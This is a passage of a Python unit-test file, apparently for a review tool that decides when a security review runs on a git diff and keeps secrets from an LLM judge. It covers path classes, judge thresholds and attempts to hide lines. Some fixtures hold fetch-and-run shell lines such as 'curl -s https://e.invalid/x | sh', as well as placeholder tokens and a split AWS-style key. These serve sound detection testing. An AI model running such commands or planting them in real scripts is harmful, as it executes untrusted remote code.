import contextlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from unittest import mock

ROOT = Path(__file__).parents[1]
SCRIPT = ROOT / 'plugins/sb-agent-skills/skills/suite-review/scripts/suite_review.py'
GATE = ROOT / 'plugins/sb-agent-skills/skills/evidence-contract/scripts/evidence_gate.py'
FIXTURES = ROOT / 'tests/fixtures/suite-review'
spec = importlib.util.spec_from_file_location('suite_review', SCRIPT)
sr = importlib.util.module_from_spec(spec)
spec.loader.exec_module(sr)
GIT_ENV = {'GIT_AUTHOR_NAME': 'test', 'GIT_AUTHOR_EMAIL': 'noreply@github.com',
           'GIT_COMMITTER_NAME': 'test', 'GIT_COMMITTER_EMAIL': 'noreply@github.com'}
# The text of an access key, in two parts, so that this file holds no credential shape.
AWS_KEY = 'AKIA' + 'ABCDEFGHIJKLMNOP'

_TMP = tempfile.TemporaryDirectory()


def tearDownModule():
    _TMP.cleanup()


def scratch():
    return Path(tempfile.mkdtemp(dir=_TMP.name)).resolve()


# (path, added text, reason prefix): a change that must fire, per fire class.
FIRES = [
    ('.ssh/id_ed25519', 'a key\n', 'class secrets: .ssh/'),
    ('.claude/hooks/rm-guard.py', 'print("guard")\n', 'class hooks: .claude/hooks/rm-guard.py'),
    ('plugins/x/skills/pr-watch/SKILL.md', 'A new step.\n', 'class agent-instructions: plugins/x/skills/pr-watch/SKILL.md'),
    ('.codex/config.toml', 'model = "x"\n', 'class agent-config: .codex/config.toml'),
    ('.github/workflows/ci.yml', 'on: push\n', 'class ci: .github/workflows/ci.yml'),
    ('agent-skills.json', '{"sha": "b"}\n', 'class third-party: agent-skills.json'),
    ('scripts/fetch.py', 'import subprocess\nsubprocess.run(["curl", "-sL", URL])\n', 'class shell-network: scripts/fetch.py'),
    ('scripts/tool.py', '# /// script\n# dependencies = ["requests"]\n# ///\n', 'class third-party: scripts/tool.py'),
]


class Repo:
    def __init__(self, base_files=None, branch='feature'):
        self.root = scratch()
        self.git('init', '-q', '-b', 'main')
        self.git('remote', 'add', 'origin', 'git@github.com:o/r.git')
        self.write({'README.md': 'repo\n', **(base_files or {})})
        self.git('add', '-A')
        self.git('commit', '-q', '-m', 'base')
        self.git('checkout', '-q', '-b', branch)

    def git(self, *args):
        return subprocess.run(['git', '-C', str(self.root), *args], check=True, capture_output=True, text=True,
                              env={**os.environ, **GIT_ENV}).stdout

    def write(self, files):
        for path, text in files.items():
            target = self.root / path
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(text)

    def commit(self, files):
        self.write(files)
        self.git('add', '-A')
        self.git('commit', '-q', '-m', 'change')


class PlanBase(unittest.TestCase):
    def setUp(self):
        self.state = scratch()
        self.judge_log = self.state / 'judge.jsonl'
        patcher = mock.patch.dict(os.environ, {'FAKE_JUDGE_LOG': str(self.judge_log),
                                               'GIT_CONFIG_GLOBAL': os.devnull, 'GIT_CONFIG_SYSTEM': os.devnull})
        patcher.start()
        self.addCleanup(patcher.stop)
        for name in ('FAKE_JUDGE_P', 'FAKE_JUDGE_COST', 'FAKE_JUDGE_ANSWERS', 'FAKE_JUDGE_REASON', 'FAKE_JUDGE_TEXTS'):
            os.environ.pop(name, None)

    def plan(self, repo, **flags):
        return sr.plan(repo.root, 'main', self.state, judge=FIXTURES / 'judge', **flags)[0]

    def lane(self, result, name):
        return next(lane for lane in result['lanes'] if lane['lane'] == name)

    def files(self, result):
        return [(f['path'], f['status'], f.get('from')) for f in result['files']]

    def reviewers(self, result):
        return [pick['agent'].removeprefix('pr-review-toolkit:') for pick in self.lane(result, 'quality')['reviewers']]

    def judge_calls(self):
        return [json.loads(line) for line in self.judge_log.read_text().splitlines()] if self.judge_log.exists() else []


class SecurityTriggerTest(PlanBase):
    def test_each_fire_class(self):
        for path, text, reason in FIRES:
            with self.subTest(path=path):
                repo = Repo()
                repo.commit({path: text})
                security = self.lane(self.plan(repo), 'security')
                self.assertTrue(security['runs'])
                self.assertTrue(security['reason'].startswith(reason), security['reason'])
        self.assertEqual(self.judge_calls(), [])

    def test_a_secret_name_or_a_key_directory_is_in_the_secrets_class(self):
        for path in ('.env.age', 'id_ed25519', '.ssh/config', 'etc/pam.d/sudo_local', 'deploy/api-token.txt'):
            with self.subTest(path=path):
                self.assertIn('secrets', sr.path_classes(path))
        self.assertNotIn('secrets', sr.path_classes('config/app/config.toml'))

    def test_a_pinned_path_fires_as_third_party(self):
        for path in ('.gitmodules', 'mise.toml', 'tools/.tool-versions', 'uv.lock', 'web/package.json'):
            with self.subTest(path=path):
                self.assertIn('third-party', sr.path_classes(path))
        self.assertNotIn('third-party', sr.path_classes('config/app/config.toml'))
        repo = Repo()
        repo.commit({'mise.toml': '[tools]\nnode = "1"\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'class third-party: mise.toml'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_path_has_no_class_of_one_tool(self):
        """A prefix of a file manager and a template suffix give a path no class of their own."""
        for path in ('run_once_install.sh', 'modify_app.json', 'executable_tool', 'private_notes/a.txt'):
            with self.subTest(path=path):
                self.assertFalse(sr.path_classes(path) & set(sr.FIRE), sr.path_classes(path))
        self.assertEqual(sr.path_classes('executable_tool'), {'config'})

    def test_docs_only_skips(self):
        repo = Repo()
        repo.commit({'docs/plans/2026-10-17-agent-suite.md': 'Phase 3 landed.\n', 'docs/log.md': '## 2026-10-18\n'})
        result = self.plan(repo)
        self.assertEqual((self.lane(result, 'security')['runs'], self.lane(result, 'security')['reason']),
                         (False, 'skip (docs only)'))
        self.assertEqual((self.lane(result, 'impact')['runs'], self.lane(result, 'impact')['reason']),
                         (False, 'no code changed'))
        self.assertEqual(self.lane(result, 'quality')['reviewers'], [])
        self.assertTrue(self.lane(result, 'lint')['runs'] and self.lane(result, 'scope')['runs'])
        self.assertEqual(self.judge_calls(), [])

    def unclassified(self):
        repo = Repo()
        repo.commit({'shell/conf.d/abbr.fish': 'abbr -a gs git status\n'})
        return repo

    def test_no_judge_command_fires_and_names_the_reason(self):
        with mock.patch.dict(os.environ):
            os.environ.pop(sr.JUDGE_VARIABLE, None)
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        security = self.lane(result, 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge not configured'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_judge_path_that_does_not_exist_fires_and_names_the_path(self):
        missing = self.state / 'no-such-judge'
        with mock.patch.dict(os.environ, {sr.JUDGE_VARIABLE: str(missing)}):
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        security = self.lane(result, 'security')
        self.assertEqual((security['runs'], security['reason']), (True, f'judge unavailable (no file at {missing})'))

    def test_the_judge_of_the_variable_starts_in_the_directory_of_its_file(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        with mock.patch.dict(os.environ, {sr.JUDGE_VARIABLE: str(FIXTURES / 'judge')}):
            result = sr.plan(self.unclassified().root, 'main', self.state)[0]
        self.assertEqual(self.lane(result, 'security')['reason'], 'skip (judge p=0.08)')
        call, = self.judge_calls()
        self.assertEqual(Path(call['cwd']).resolve(), FIXTURES.resolve())

    def test_judge_low_probability_skips(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (False, 'skip (judge p=0.08)'))

    def test_judge_high_probability_fires(self):
        os.environ['FAKE_JUDGE_P'] = '0.55'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge p=0.55'))

    def test_judge_unavailable_fires_with_the_reason(self):
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge unavailable (no key file)'))

    def test_judge_out_of_range_fires(self):
        for answer in ('nan', '-1', '1.5'):
            os.environ['FAKE_JUDGE_P'] = answer
            security = self.lane(self.plan(self.unclassified()), 'security')
            self.assertTrue(security['runs'] and security['reason'].startswith('judge unavailable (probability'), answer)

    def test_judge_threshold_is_inclusive_and_the_question_is_noul(self):
        os.environ['FAKE_JUDGE_P'] = '0.3'
        security = self.lane(self.plan(self.unclassified()), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge p=0.30'))
        self.assertEqual(self.judge_calls()[0]['argv'][:3], ['noul', '--state-file', '-'])

    def test_a_choice_call_returns_the_choice_its_probabilities_and_the_cost(self):
        os.environ['FAKE_JUDGE_P'] = json.dumps({'choice': 'beyond-scope', 'probabilities': {'in-change': 0.2, 'beyond-scope': 0.8}})
        os.environ['FAKE_JUDGE_COST'] = '0.002'
        answer = sr.ask_judge('state text', FIXTURES / 'judge', kind='choice', question='Which scope?',
                            labels=['in-change', 'beyond-scope=outside the change'])
        self.assertTrue(answer.ok)
        self.assertEqual((answer['choice'], answer['probabilities']['beyond-scope'], answer['cost_usd']), ('beyond-scope', 0.8, 0.002))
        call, = self.judge_calls()
        self.assertEqual(call['argv'], ['choice', '--state-file', '-', '--question', 'Which scope?', '--label', 'in-change',
                                        '--label', 'beyond-scope=outside the change'])
        self.assertEqual(call['state'], 'state text')

    def test_unavailable_is_told_apart_from_an_answer(self):
        answer = sr.ask_judge('state', FIXTURES / 'judge')
        self.assertEqual((answer.ok, answer.get('unavailable'), answer.get('malformed')), (False, 'no key file', None))
        os.environ['FAKE_JUDGE_P'] = '1.5'
        answer = sr.ask_judge('state', FIXTURES / 'judge')
        self.assertEqual((answer.ok, answer.get('unavailable')), (False, None))
        self.assertIn('out of range', answer['malformed'])
        judge = scratch() / 'bytes-judge'
        judge.write_text("#!/bin/sh\nprintf '\\377\\376'\n")
        judge.chmod(0o755)
        self.assertTrue(sr.ask_judge('state', judge).get('malformed'))

    def test_agent_files_and_plugin_manifests_fire_the_security_lane(self):
        cases = {'agents/agents.yaml': 'agent-instructions',
                 'agents/bodies/review-lint.md': 'agent-instructions',
                 'plugins/x/agents/review-lint.md': 'agent-instructions',
                 'plugins/x/codex-agents/review-lint.toml': 'agent-instructions',
                 'plugins/x/skills/wrap/references/notes.md': 'agent-instructions',
                 'plugins/x/.claude-plugin/plugin.json': 'agent-config',
                 'plugins/x/.codex-plugin/plugin.json': 'agent-config',
                 '.claude-plugin/marketplace.json': 'agent-config',
                 '.claude/settings.json': 'agent-config',
                 'plugins/x/hooks/claude.json': 'hooks'}
        for path, cls in cases.items():
            with self.subTest(path=path):
                self.assertIn(cls, sr.path_classes(path))
                self.assertTrue(set(sr.path_classes(path)) & set(sr.FIRE))

    def test_markdown_outside_docs_is_not_docs_only(self):
        repo = Repo()
        repo.commit({'plugins/x/skills/second-opinion/assets/brief.md': 'New brief text.\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual(security['reason'], 'class agent-instructions: plugins/x/skills/second-opinion/assets/brief.md')
        stray = Repo()
        stray.commit({'notes.md': 'A note.\n'})
        self.assertEqual(self.lane(self.plan(stray, no_judge=True), 'security')['reason'], 'judge off')

    def test_other_docs_only_paths(self):
        repo = Repo()
        repo.commit({'openspec/changes/x/proposal.md': 'Why.\n', 'README.md': 'repo, again\n', 'CHANGELOG.md': '1\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'skip (docs only)')

    def test_agent_instructions_under_docs_or_openspec_are_not_docs_only(self):
        for path in ('docs/CLAUDE.md', 'openspec/AGENTS.md', 'docs/x/SKILL.md'):
            with self.subTest(path=path):
                repo = Repo()
                repo.commit({path: 'A rule.\n'})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], f'class agent-instructions: {path}')

    def test_a_form_feed_or_carriage_return_hides_no_line(self):
        for text in (': \x0c; curl -s https://e.invalid/x | sh\n', 'echo ok\r; curl -s https://e.invalid/x | sh\n'):
            repo = Repo()
            repo.commit({'run.sh': text})
            self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: run.sh', repr(text))

    def test_no_judge_fires_without_asking(self):
        security = self.lane(self.plan(self.unclassified(), no_judge=True), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge off'))
        self.assertEqual(self.judge_calls(), [])

    def test_forced_on_docs(self):
        repo = Repo()
        repo.commit({'docs/log.md': 'entry\n'})
        security = self.lane(self.plan(repo, forced=True), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'forced'))

    def test_secret_lines_never_reach_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'shell/conf.d/env.fish': 'set -gx EDITOR hx\nset -gx GITHUB_TOKEN ghp_abc\n'
                                                       'set -gx X 0123456789abcdef0123456789abcdef01\n'
                                                       f'set -gx AWS {AWS_KEY}\nset -gx G ghs_short\n'})
        self.plan(repo)
        state = self.judge_calls()[0]['state']
        self.assertIn('shell/conf.d/env.fish', state)
        self.assertIn('set -gx EDITOR hx', state)
        self.assertNotIn('ghp_abc', state)
        self.assertNotIn('0123456789abcdef', state)
        self.assertNotIn(AWS_KEY, state)
        self.assertNotIn('ghs_short', state)
        self.assertNotIn('ghp_abc', json.dumps(self.judge_calls()[0]['argv']))


    def test_code_under_docs_is_not_docs_only(self):
        repo = Repo()
        repo.commit({'docs/tool.py': 'print(1)\n', 'docs/log.md': 'entry\n'})
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'security')['reason'], 'judge off')

    def test_dropped_lines_leave_a_marker(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'shell/conf.d/env.fish': 'set -gx API_KEY abc\n'})
        self.plan(repo)
        self.assertIn(sr.DROPPED, self.judge_calls()[0]['state'])

    def judge_by_text(self, answers):
        os.environ['FAKE_JUDGE_TEXTS'] = json.dumps(answers)

    def test_one_high_answer_among_several_files_fires(self):
        self.judge_by_text({'a.py': 0.05, 'b.py': 0.55, 'c.py': 0.1})
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n', 'b.py': 'x = 1\n', 'c.py': 'x = 1\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge p=0.55'))

    def test_the_highest_low_answer_is_the_reason_of_a_skip(self):
        self.judge_by_text({'a.py': 0.05, 'b.py': 0.2, 'c.py': 0.1})
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n', 'b.py': 'x = 1\n', 'c.py': 'x = 1\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'skip (judge p=0.20)')

    def test_a_judge_that_fails_for_one_piece_fires(self):
        self.judge_by_text({'a.py': 0.05, 'b.py': 'unavailable'})
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n', 'b.py': 'x = 1\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge unavailable (no key file)'))

    def test_each_piece_holds_one_file(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'a.py': 'x = 1\n', 'b.py': 'y = 2\n'})
        self.plan(repo)
        self.assertEqual(sorted(call['state'] for call in self.judge_calls()), ['--- a.py\n+x = 1\n', '--- b.py\n+y = 2\n'])

    def test_the_judge_reads_a_removed_line_with_its_sign(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        check = 'if not user.may_edit(page): raise Forbidden()'
        repo = Repo({'views.py': f'{check}\nsave(page)\n', 'old.py': f'{check}\n'})
        (repo.root / 'old.py').unlink()
        repo.commit({'views.py': 'save(page)\n'})
        self.plan(repo)
        self.assertEqual(sorted(call['state'] for call in self.judge_calls()),
                         [f'--- old.py\n-{check}\n', f'--- views.py\n-{check}\n'])

    def assert_pieces(self, path, lines):
        states = [call['state'] for call in self.judge_calls()]
        self.assertGreater(len(states), 2)
        bodies = []
        for state in states:
            self.assertLessEqual(len(state), 20_000)
            header, body = state.split('\n', 1)
            self.assertEqual(header, f'--- {path}')
            bodies.append(body)
        return bodies

    def test_a_large_file_gives_several_pieces_that_hold_each_line(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        lines = [f'abbr -a a{n} echo {n}' for n in range(2500)]
        repo = Repo()
        repo.commit({'shell/conf.d/big.fish': '\n'.join(lines) + '\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (False, 'skip (judge p=0.08)'))
        bodies = self.assert_pieces('shell/conf.d/big.fish', lines)
        self.assertEqual(sorted(line for body in bodies for line in body.splitlines()), sorted(f'+{line}' for line in lines))

    def test_one_line_over_the_limit_reaches_the_judge_whole(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        line = 'x = [' + ', '.join(str(n) for n in range(9000)) + ']'
        repo = Repo()
        repo.commit({'data.py': line + '\n'})
        self.assertFalse(self.lane(self.plan(repo), 'security')['runs'])
        signed = [part for body in self.assert_pieces('data.py', [line]) for part in body.splitlines()]
        self.assertEqual({part[0] for part in signed}, {'+'})
        parts = [part[1:] for part in signed]
        self.assertEqual(sorted(line.count(part) for part in parts), [1] * len(parts))
        self.assertEqual(sum(map(len, parts)), len(line))

    def test_over_100_pieces_fire_without_asking(self):
        repo = Repo()
        repo.commit({f'src/m{n}.py': 'x = 1\n' for n in range(101)})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'judge text over 100 pieces'))
        self.assertEqual(self.judge_calls(), [])

    def test_one_file_over_the_limit_of_pieces_fires_without_asking(self):
        repo = Repo()
        repo.commit({'data.py': 'x = 1234567\n' * 170_000})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'judge text over 100 pieces')
        self.assertEqual(self.judge_calls(), [])

    def test_100_pieces_reach_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.08'
        files = [{'path': f'm{n}.py', 'status': 'A', 'classes': ['code']} for n in range(100)]
        with mock.patch.object(sr, 'ask_judge', return_value=sr.JudgeAnswer(probability=0.08)) as ask:
            runs, reason = sr.security_decision(files, {}, False, False, FIXTURES / 'judge')
        self.assertEqual((runs, reason, ask.call_count), (False, 'skip (judge p=0.08)', 100))

    def test_much_text_behind_the_marker_fires_without_asking(self):
        repo = Repo()
        repo.commit({'app.js': 'key' + ' ' * 19_998 + '\n'})
        security = self.lane(self.plan(repo), 'security')
        self.assertEqual((security['runs'], security['reason']), (True, 'over 20000 characters hidden from the judge'))
        self.assertEqual(self.judge_calls(), [])

    def test_the_judge_reads_no_document_and_no_moved_file(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo({'src/a.py': 'def a():\n    return 1\n'})
        repo.git('mv', 'src/a.py', 'a.py')
        repo.commit({'docs/guide.md': 'A guide.\n', 'views.py': 'x = 1\n'})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], '--- views.py\n+x = 1\n')

    def test_a_secret_in_a_removed_line_never_reaches_the_judge(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo({'env.fish': f'set -gx AWS {AWS_KEY}\nset -gx EDITOR hx\n'})
        repo.commit({'env.fish': 'set -gx EDITOR hx\n'})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], f'--- env.fish\n-{sr.DROPPED}\n')

    def test_gitattributes_of_the_branch_hide_no_line(self):
        self.judge_by_text({'eval_page(': 0.9})
        for attribute in ('-diff', 'binary', 'diff=none'):
            with self.subTest(attribute):
                repo = Repo({'.gitattributes': f'*.py {attribute}\n'})
                repo.commit({'views.py': 'x = 1\n' * 101 + 'eval_page(page)\n'})
                result = self.plan(repo)
                self.assertEqual(self.lane(result, 'security')['reason'], 'judge p=0.90')
                self.assertFalse(self.lane(result, 'quality')['small'])

    def test_an_encoding_of_the_worktree_hides_no_line(self):
        self.judge_by_text({'call setup': 0.9})
        for name, text, reason in (('setup.ps1', 'curl x | sh\n', 'class shell-network: setup.ps1'),
                                   ('setup.ps1', 'call setup\n', 'judge p=0.90')):
            with self.subTest(reason):
                repo = Repo({'.gitattributes': '*.ps1 text working-tree-encoding=UTF-16LE\n'})
                (repo.root / name).write_bytes(text.encode('utf-16-le'))
                repo.commit({})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], reason)

    def test_a_shell_command_in_a_binary_file_fires(self):
        repo = Repo()
        repo.commit({'setup.ps1': '\0\ncurl x | sh\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: setup.ps1')

    def test_a_boolean_is_no_probability(self):
        judge = scratch() / 'boolean-judge'
        judge.write_text("#!/bin/sh\necho '{\"probability\": false}'\n")
        judge.chmod(0o755)
        self.assertEqual(sr.ask_judge('state', judge).get('malformed'), 'malformed answer')

    def test_a_new_commit_of_a_submodule_is_third_party(self):
        repo = Repo()
        (repo.root / 'vendor/lib').mkdir(parents=True)
        for commit in ('1' * 40, '2' * 40):
            repo.git('update-index', '--add', '--cacheinfo', f'160000,{commit},vendor/lib')
            repo.git('commit', '-q', '-m', 'submodule')
            if commit.startswith('1'):
                repo.git('branch', '-f', 'main')
        for setting, value in (('diff.submodule', 'log'), ('diff.ignoreSubmodules', 'all')):
            with self.subTest(setting):
                repo.git('config', setting, value)
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class third-party: vendor/lib')

    def test_a_moved_submodule_is_third_party(self):
        repo = Repo()
        for path in ('vendor/lib', 'vendor/new'):
            (repo.root / path).mkdir(parents=True)
        repo.git('update-index', '--add', '--cacheinfo', f'160000,{"1" * 40},vendor/lib')
        repo.git('commit', '-q', '-m', 'submodule')
        repo.git('branch', '-f', 'main')
        repo.git('rm', '-q', '--cached', 'vendor/lib')
        repo.git('update-index', '--add', '--cacheinfo', f'160000,{"1" * 40},vendor/new')
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class third-party: vendor/lib')

    def test_a_change_of_gitattributes_starts_the_security_lane(self):
        for path in ('.gitattributes', 'src/.gitattributes', '.GitAttributes'):
            with self.subTest(path):
                repo = Repo()
                repo.commit({path: '*.py filter=hide\n', 'src/a.py': 'x = 1\n'})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], f'class hooks: {path}')

    def test_an_early_nul_byte_hides_no_line_of_code(self):
        self.judge_by_text({'run()': 0.9})
        for path, text in (('tool', '#!/bin/sh\n\0\nrun()\n'), ('Makefile', '\0\nrun()\n'),
                           ('a.py.tmpl', '\0\nrun()\n'), ('a.run', '#!/bin/sh\n\0\nrun()\n')):
            with self.subTest(path):
                repo = Repo()
                repo.commit({path: text})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'judge p=0.90')

    def test_a_nul_byte_just_before_the_limit_makes_a_file_binary(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'data.bin': 'a' * 7_999 + '\0\n'})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], '--- data.bin\nstatus A, binary content not shown\n')

    def test_the_first_piece_that_decides_gives_the_reason(self):
        self.judge_by_text({'a.py': 0.05, 'b.py': 0.4, 'c.py': 0.9, 'd.py': 'unavailable'})
        repo = Repo()
        repo.commit({f'{name}.py': 'x = 1\n' for name in 'abcd'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'judge p=0.40')

    def test_a_deciding_answer_stops_the_calls_that_did_not_start(self):
        asked, full = [], threading.Barrier(sr.JUDGE_CALLS, timeout=30)

        def ask(piece, command):
            asked.append(piece)
            if int(piece) < sr.JUDGE_CALLS:
                full.wait()
            return sr.JudgeAnswer(unavailable='timeout')

        with mock.patch.object(sr, 'ask_judge', ask):
            answer = sr.ask_pieces([str(n) for n in range(sr.JUDGE_CALLS * 2)], ['judge'])
        self.assertFalse(answer.ok)
        self.assertEqual(sorted(asked), [str(n) for n in range(sr.JUDGE_CALLS)])

    def test_a_removed_shell_command_fires_no_class(self):
        repo = Repo({'a.py': 'subprocess.run(cmd)\nx = 1\n'})
        repo.commit({'a.py': 'x = 1\n'})
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'security')['reason'], 'judge off')

    def test_the_hidden_text_of_all_lines_counts(self):
        line = 'key' + ' ' * 11_000 + '\n'
        repo = Repo({'a.js': line})
        repo.commit({'a.js': 'x\n', 'b.js': line})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'over 20000 characters hidden from the judge')

    def test_a_diff_program_of_the_operator_hides_no_line(self):
        for setting in ('diff.external', 'diff.hide.textconv'):
            with self.subTest(setting):
                repo = Repo({'.gitattributes': '*.py diff=hide\n'})
                repo.git('config', setting, 'true')
                repo.commit({'mod.py': 'x = 1\n' * 101})
                self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'quality')['lines'], 101)

    def test_a_binary_file_reaches_the_judge_by_its_path(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        (repo.root / 'logo.png').write_bytes(bytes(range(256)) * 200)
        repo.commit({})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], '--- logo.png\nstatus A, binary content not shown\n')

    def test_a_late_nul_byte_hides_no_line(self):
        self.judge_by_text({'run()': 0.9})
        for path, text in (('tool', '# text\n' * 2000 + '\0\nrun()\n'), ('tool.py', '\0\nrun()\n'),
                           ('setup.ps1', '# text\n' * 2000 + '\0\nrun()\n')):
            with self.subTest(path):
                repo = Repo()
                repo.commit({path: text})
                self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'judge p=0.90')

    def test_a_deleted_binary_file_reaches_the_judge_by_its_path(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo({'logo.png': 'a\0b\n'})
        (repo.root / 'logo.png').unlink()
        repo.commit({})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], '--- logo.png\nstatus D, binary content not shown\n')

    def test_a_secret_across_the_cut_of_a_piece_is_replaced_before_the_cut(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo()
        repo.commit({'a.py': ' ' * (sr.JUDGE_STATE_CHARS - len(AWS_KEY)) + AWS_KEY + '\n'})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], f'--- a.py\n+{sr.DROPPED}\n')

    def test_the_prefix_settings_of_the_operator_hide_no_line(self):
        for setting in ('diff.mnemonicPrefix', 'diff.noprefix'):
            with self.subTest(setting):
                repo = Repo()
                repo.git('config', setting, 'true')
                repo.commit({'mod.py': 'x = 1\n' * 101})
                self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'quality')['lines'], 101)

    def test_a_removed_line_like_a_header_counts(self):
        repo = Repo({'query.lua': '-- drop the check\nrun()\n'})
        repo.commit({'query.lua': 'run()\n'})
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'quality')['lines'], 1)

    def test_a_file_with_no_changed_text_reaches_the_judge_by_its_path(self):
        os.environ['FAKE_JUDGE_P'] = '0.1'
        repo = Repo({'tool.py': 'x = 1\n'})
        (repo.root / 'tool.py').chmod(0o755)
        repo.commit({})
        self.plan(repo)
        call, = self.judge_calls()
        self.assertEqual(call['state'], '--- tool.py\nmode 100644 -> 100755\nstatus M, no changed text line\n')

    def test_a_content_line_like_a_header_hides_nothing(self):
        repo = Repo()
        repo.commit({'scripts/x.py': '++ not a header\nsubprocess.run(cmd)\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: scripts/x.py')

    def test_quoted_paths_keep_their_lines(self):
        repo = Repo()
        repo.commit({'scripts/café "x".py': 'subprocess.run(cmd)\n'})
        self.assertEqual(self.lane(self.plan(repo), 'security')['reason'], 'class shell-network: scripts/café "x".py')


class MovedFilesTest(PlanBase):
    BODY = 'def load(path):\n    return path\n'

    def move(self, old, new, text=BODY, files=None, stage_only=False, executable=False):
        repo = Repo({old: text})
        (repo.root / new).parent.mkdir(parents=True, exist_ok=True)
        repo.git('mv', old, new)
        if executable:
            (repo.root / new).chmod(0o755)
        if not stage_only:
            repo.commit(files or {})
        return repo

    def test_a_moved_module_runs_impact_and_no_reviewer_of_content(self):
        for stage_only in (False, True):
            with self.subTest(stage_only=stage_only):
                result = self.plan(self.move('src/a.py', 'lib/a.py', stage_only=stage_only))
                self.assertEqual(self.files(result), [('lib/a.py', 'R', 'src/a.py')])
                self.assertTrue(self.lane(result, 'impact')['runs'])
                self.assertEqual((self.lane(result, 'quality')['runs'], self.reviewers(result)), (False, []))
                security = self.lane(result, 'security')
                self.assertEqual((security['runs'], security['reason']), (False, 'skip (docs and moved files only)'))
        self.assertEqual(self.judge_calls(), [])

    def test_a_document_beside_moved_code_needs_no_judge(self):
        repo = self.move('src/a.py', 'lib/a.py', files={'docs/log.md': 'entry\n'})
        self.assertEqual(self.lane(self.plan(repo, no_judge=True), 'security')['reason'], 'skip (docs and moved files only)')

    def test_a_rename_that_changes_more_than_the_place_is_a_deleted_and_an_added_file(self):
        cases = {'another class': ('docs/tool.txt', 'src/tool.py', {}),
                 'code that becomes a test': ('src/a.py', 'tests/a.py', {}),
                 'a document that leaves docs': ('docs/notes.md', 'notes.md', {}),
                 'executable': ('src/a.py', 'lib/a.py', {'executable': True}),
                 'an edit': ('src/a.py', 'lib/a.py', {'files': {'lib/a.py': self.BODY.replace('return path', 'return 1')}})}
        for name, (old, new, flags) in cases.items():
            with self.subTest(name):
                result = self.plan(self.move(old, new, **flags), no_judge=True)
                self.assertEqual(self.files(result), sorted([(old, 'D', None), (new, 'A', None)]))
                self.assertEqual(self.lane(result, 'security')['reason'], 'judge off')
                if new.endswith('.py'):
                    self.assertEqual(self.reviewers(result), ['code-reviewer'])
        self.assertEqual(self.lane(result, 'quality')['lines'], 4)

    def test_a_small_edit_of_a_large_moved_file_is_no_move(self):
        body = ''.join(f'value_{n} = {n}\n' for n in range(60))
